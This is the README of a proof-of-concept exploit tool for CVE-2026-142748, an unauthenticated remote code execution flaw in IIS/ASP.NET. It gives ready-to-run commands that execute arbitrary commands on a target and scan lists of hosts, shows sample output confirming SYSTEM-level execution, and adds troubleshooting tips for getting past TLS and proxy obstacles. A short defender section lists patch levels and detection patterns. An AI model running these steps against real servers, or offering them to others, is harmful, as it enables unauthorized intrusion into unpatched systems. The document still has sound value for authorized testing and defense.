# NemesIIS PoC — CVE-2026-142748

Proof-of-concept for **CVE-2026-142748**, an unauthenticated remote code
execution vulnerability in Microsoft IIS / ASP.NET Framework (disclosed and
patched in the December 2026 Patch Tuesday, CVSS 9.8, actively exploited
in the wild, listed in the CISA KEV catalog).

> ⚠️ **AUTHORIZED TESTING ONLY.** Run this only against systems you own or
> have explicit written permission to test. Unauthorized use is illegal.

## What it does

Sends a single crafted HTTP `GET` request that injects VB.NET code into the
ASP.NET dynamic compilation pipeline. When IIS compiles the targeted page
(a WinSxS copy of the ASP.NET Web Administration Tool), the injected code
runs **at compile time** — no authentication, no memory corruption, one
request.

The PoC runs your command (default: `whoami`) and prints its output, or
confirms execution via a nonce-tagged `X-NemesIIS` response header.

## Requirements

- Python 3.8+ (standard library only — no pip installs)
- Network reachability to the target on TCP 80/443

## Quick start

```bash
# simplest — run "whoami" on the target
python3 nemesiis_poc.py -t http://192.168.1.50

# HTTPS target with a self-signed certificate (very common on IIS)
python3 nemesiis_poc.py -t https://192.168.1.50 -k

# run a different command
python3 nemesiis_poc.py -t http://192.168.1.50 -c "ipconfig /all"

# scan a list of targets
python3 nemesiis_poc.py -f targets.txt -c whoami

# see the exact requests without sending anything
python3 nemesiis_poc.py -t http://192.168.1.50 --dry-run

# full HTTP responses for troubleshooting
python3 nemesiis_poc.py -t http://192.168.1.50 -v
```

## Output you'll see

```
[+] RCE CONFIRMED — command output:
      │ nt authority\system
```

Diagnostic messages tell you *why* a target didn't confirm:

| Message | Meaning |
|---|---|
| `bare Bad Request — typical of a PATCHED IIS build` | host is patched; scanning stops after 2 tries |
| `rejected by http.sys before IIS` | URL killed at driver level |
| `ASP.NET maxUrlLength limit hit` | site's URL length policy blocks the payload |
| `LIKEN VULNERABLE (below 4.8.4813.0)` | fingerprint from the verbose error page |

## Affected versions

| Component | Fixed build (Dec 2026) |
|---|---|
| .NET Framework 3.5 | 2.0.50727.9192 |
| .NET 4.6.2 – 4.7.2 | 4.7.4152.0 |
| .NET Framework 4.8 | 4.8.4813.0 |
| .NET Framework 4.8.1 | 4.8.9366.0 |

Windows Server 2012 R2 has **no fix** — isolate or mitigate instead.

## Mitigations (defenders)

1. **Patch** — install the December 2026 .NET Framework cumulative update.
2. Block requests whose path starts with `/(X(A))/` or contains `%E2%80%A8`
   / `...` traversal at the WAF/reverse proxy.
3. Remove/rename ASP.NET client-side script and Web Administration files if
   unused; set `maxUrlLength` explicitly in `web.config`.
4. Hunt in IIS logs for `/(X(A))/` and `WinSxS` path patterns.

## Troubleshooting

- **`CERTIFICATE_VERIFY_FAILED`** → add `-k` (self-signed cert is normal on IIS).
- **Handshake failures on old servers** → the tool auto-falls back to legacy
  TLS (1.0/1.1 + all ciphers) on retry.
- **`500` after a delay** → the page compiled but the command may have failed;
  try `-v` and a simpler command first.
- **No output but header confirmed** → a proxy rewrote the body; execution
  still happened — use `-v` to inspect.

## Credits

Technique and WinSxS vehicle research from the public reference PoC
(dinosn/CVE-2026-142748). This script is a cleaned-up, operator-friendly
wrapper around the same injection method.
